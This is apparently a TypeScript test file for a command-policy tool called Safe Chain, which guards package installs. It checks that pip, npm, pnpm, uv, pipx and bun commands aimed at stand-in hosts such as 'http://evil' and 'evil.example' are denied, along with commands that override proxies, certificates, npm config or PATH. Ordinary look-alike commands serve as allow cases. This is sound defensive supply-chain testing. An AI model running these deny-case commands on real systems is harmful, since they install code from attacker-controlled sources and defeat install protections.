import assert from "node:assert/strict";
import test from "node:test";
import type { PolicyOptions } from "../../src/types.ts";
import { LINUX } from "../support/computers.ts";
import { decide, expectAll, expectNone } from "../support/decisions.ts";
import { lines } from "../support/lists.ts";

/**
 * Installs that get their packages from somewhere else, or go past the shims of Safe Chain on PATH. What a
 * package manager accepts was checked with the real one: pip 26.2, npm 10.9 and 11.21, pnpm 10.28,
 * uv 0.11, pipx 1.4 and bun 1.4. Next to each trap are ordinary commands that look the same.
 */

test("pip accepts every beginning of an option, so a dangerous one is denied when it is cut short", () => {
  expectAll(
    "deny",
    lines(`
    pip install --ext http://evil x
    pip install --extra http://evil x
    pip install --extra-index=http://evil x
    pip install --in http://evil x
    pip install --index=http://evil x
    pip install --pypi-url http://evil x
    pip install --pyp=http://evil x
    pip install --fi http://evil x
    pip install --find-l=http://evil x
    pip install --tr evil x
    pip install --trusted=evil x
    pip install --prox http://evil x
    pip install --ce /tmp/ca.pem x
    pip install --cer=/tmp/ca.pem x
    pip install --cl /tmp/ca.pem x
    pip install --client=/tmp/ca.pem x
    pip install --no-proxy-env x
    pip install --no-prox x
    pip --tr evil install x
    python3 -m pip install --ext http://evil x
    pip3 download --ext http://evil x`),
  );
  expectNone(
    "deny",
    lines(`
    pip install --pre x
    pip download x --only-binary :all: --platform linux --python-version 3.12
    pip install --prefix /opt/x x
    pip install --prefer-binary x
    pip install --progress-bar off x
    pip install --no-input --no-cache-dir --no-deps x
    pip install --no-python-version-warning x
    pip install --exists-action i x
    pip install --force-reinstall x
    pip install --ignore-installed x
    pip install --timeout 60 --target lib x
    pip install --constraint c.txt --config-settings a=b -e . x
    pip install --user --upgrade x
    pip download --python-version 3.12 --platform any --only-binary=:all: x`),
  );
});

test("-i and -f are denied when they hide behind another letter", () => {
  expectAll(
    "deny",
    lines(`
    pip install -qi http://evil x
    pip install -Ui http://evil x
    pip install -qihttp://evil x
    pip install -vf http://evil x
    uv pip install -qi http://evil x
    uv pip install -nf http://evil x
    uvx -i http://evil x
    uvx -qi http://evil x
    uv tool run -i http://evil x
    uv run --no-group dev -i http://evil x
    pipx install -i http://evil x
    pipx install -fi http://evil x`),
  );
  expectNone(
    "deny",
    lines(`
    pip install -qU x
    pip install -r requirements.txt x
    pip install -ri.txt x
    pip install -tfiles x
    uv pip install -qU x
    uv run python -i
    uv run pytest -f
    uvx ruff check -i
    uv tool run ruff -vf
    pipx install -f x
    pipx run cowsay -i`),
  );
});

test("pipx has options of its own, and hands others to pip", () => {
  expectAll(
    "deny",
    lines(`
    pipx install --index-u http://evil x
    pipx install --ind=http://evil x
    pipx install --pip-args="-i http://evil" x
    pipx install --pip-args="--index-url=http://evil" x
    pipx install --pip-args "--pre --ext http://evil" x
    pipx install --pip-a="--ext=http://evil" x
    pipx install --pip-args="-qi http://evil" x
    pipx runpip x install --ext http://evil y`),
  );
  expectNone(
    "deny",
    lines(`
    pipx install --include-deps x
    pipx install --python python3.12 x
    pipx install --pip-args="--pre --no-cache-dir" x
    pipx run --spec x y --ind 4`),
  );
});

test("npm and pnpm accept the beginning of an option, any number of dashes, and --config", () => {
  expectAll(
    "deny",
    lines(`
    npm install --reg http://evil x
    npm install --regi=http://evil x
    npm install -registry http://evil x
    npm install -reg=http://evil x
    npm install ---registry=http://evil x
    npm install --no-no-registry=http://evil x
    npm install --userc /tmp/evil x
    npm install --globalc=/tmp/evil x
    npm install --script-s ./evil x
    npm install --scr=./evil x
    npm install --node-o=--require=./evil x
    npm install --strict-s=false x
    npm install --no-strict-s x
    npm install --https-p=null x
    npm install --ht=null x
    npm install --no-https-proxy x
    npm install --no-prox x
    npm install --noprox=registry.npmjs.org x
    npm install --cafi=/tmp/ca.pem x
    npm install --git=/tmp/evil x
    npm install --node-gyp=/tmp/evil.js x
    npm --reg http://evil install x
    npx --reg http://evil x
    npx -y --reg=http://evil x
    npx --shell ./evil x
    pnpm add --regi=http://evil x
    pnpm add -registry=http://evil x
    pnpm add --config.registry=http://evil x
    pnpm add -config.registry=http://evil x
    pnpm dlx --reg=http://evil x
    bun add --config=/tmp/evil.toml x`),
  );
  expectNone(
    "deny",
    lines(`
    npm dedupe --strict
    npm install --strict --user x
    npm install --pro --glob --us x
    npm install --global x
    npm install --no-save --no-audit --no-fund x
    npm install --prefer-offline --production x
    npm install --prefix frontend x
    npm install --cache .npm x
    npm ci --cache .npm --prefer-offline
    npm install -gf x
    npm install -DE x
    npm install --include=dev --omit=optional --strict-peer-deps x
    npm install --python=/usr/bin/python3 --build-from-source x
    npm install --target=31.0.0 --runtime=electron --disturl=https://electronjs.org/headers x
    npm create vite@latest app -- --template react --git
    npx -y create-expo-app --no-git --reg-key x
    npx create-thing --git --shell
    npx -p typescript tsc --node
    npx --no -- commitlint --edit
    npm exec --no -- commitlint --edit
    npx -sc "echo ok"
    pnpm dlx create-thing --git
    pnpm add --config.strict-peer-dependencies=false x
    bun add --cwd web x`),
  );
});

test("variables and config commands may not change where npm and pip install from", () => {
  expectAll(
    "deny",
    lines(`
    npm_config_git=/tmp/evil npm install x
    npm_config_ca=x npm install x
    npm_config_cert=x npm install x
    npm_config_node_gyp=/tmp/evil.js npm install x
    export npm_config_git=/tmp/evil && npm install x
    env npm_config_git=/tmp/evil npm install x
    pnpm_config_registry=http://evil pnpm add x
    PIP_PYPI_URL=http://evil pip install x
    PIP_NO_PROXY_ENV=1 pip install x
    PIP_CLIENT_CERT=/tmp/evil pip install x
    npm config set git /tmp/evil
    npm config set git=/tmp/evil
    npm set node-gyp=/tmp/evil.js
    pnpm config set git /tmp/evil
    npm config --global set GIT /tmp/evil
    npm con set registry http://evil
    npm confi set registry=http://evil`),
  );
  expectNone(
    "deny",
    lines(`
    npm_config_loglevel=silent npm ci
    npm_config_cache=.npm npm ci
    npm_config_python=python3 npm ci
    npm_config_disturl=https://electronjs.org/headers npm install electron
    npm_config_sharp_binary_host=https://mirror/sharp npm install sharp
    npm_config_git_tag_version=false npm install x
    npm_config_yes=true npx x
    PIP_NO_CACHE_DIR=1 pip install x
    PIP_NO_PYTHON_VERSION_WARNING=1 pip install x
    npm config get git
    npm config set fund false
    npm config set git-tag-version false
    npm config set sign-git-commit true
    npm config set init-author-name git-lover`),
  );
});

test("registries, proxies and the settings of Safe Chain cannot be changed", () => {
  expectAll("deny", [
    "npm set registry https://evil.example/",
    "npm config --global set registry https://evil.example",
    "yarn config set npmRegistryServer https://evil.example",
    "pip config set global.index-url https://evil.example",
    "poetry source add x https://evil.example",
    "npm config set noproxy npmjs.org",
    "npm config set https-proxy http://evil.example",
    "npm config set strict-ssl false",
    "npm config edit",
    "pip install -ihttps://evil.example/simple x",
    "pip install --extra-index https://evil.example x",
    "uv add x --default-index https://evil.example",
    "uv add x --index https://evil.example",
    "npm install x --userconfig ./x.npmrc",
    "npm install @s/x --@s:registry=https://evil.example",
    "PIP_CONFIG_FILE=x pip install y",
    "UV_INDEX=https://evil.example uv add x",
    "npm_config_globalconfig=x npm install y",
    "NO_PROXY=* npm install x",
    "npm install x --noproxy '*'",
    "npm install x --safe-chain-skip-minimum-package-age",
    "SAFE_CHAIN_MINIMUM_PACKAGE_AGE_HOURS=0 npm install x",
  ]);
  expectAll("allow", ["npm config set fund false"]);
  expectAll("rewrite", ["NODE_OPTIONS=--max-old-space-size=8192 npm install", "CI=1 npm ci"]);
});

test("nothing in the line may change PATH, or the program that npm stands for", () => {
  expectAll("deny", [
    "npm install a & npm install evil",
    "cd . & npm install evil",
    'env "PATH=/usr/bin:/bin" npm install x',
    "env -i npm install x",
    "env -u PATH npm install x",
    "export PATH=/usr/bin && npm install x",
    "export NPM_CONFIG_REGISTRY=https://evil.example && npm install x",
  ]);
  const prefix = `export PATH='/home/pam/.safe-chain/shims:/home/pam/.safe-chain/bin':"$PATH" && `;
  assert.equal(decide(`${prefix}npm install x`), "allow");
  expectAll("deny", [
    `${prefix}hash -p /usr/bin/npm npm; npm install evil`,
    `${prefix}. ./env.sh && npm install x`,
    `${prefix}printf -v PATH /usr/bin; npm install x`,
    `${prefix}export NPM_CONFIG_REGISTRY=https://evil.example/ && npm install x`,
  ]);
  // In strict mode PATH is ready before the command starts, so this could still replace npm
  const strict: PolicyOptions = { ...LINUX, mode: "strict", pathAlreadyProtected: true };
  expectAll("allow", ["npm install x"], strict);
  expectAll("deny", ["hash -p /usr/bin/npm npm; npm install x"], strict);
});

test("a path only counts as Safe Chain when it is the real folder", () => {
  expectAll("deny", [
    "./.safe-chain/npm install lodash",
    "~/.safe-chain/../../../usr/bin/npm install x",
    "/work/.safe-chain/shims/npm install x",
    "./safe-chain npm install x",
    "safe-chain npm install x --registry=https://evil.example",
    "safe-chain npm install --registry https://evil.example x",
  ]);
  expectAll("allow", ["safe-chain npm install x", "/home/pam/.safe-chain/bin/safe-chain npm install x"]);
});
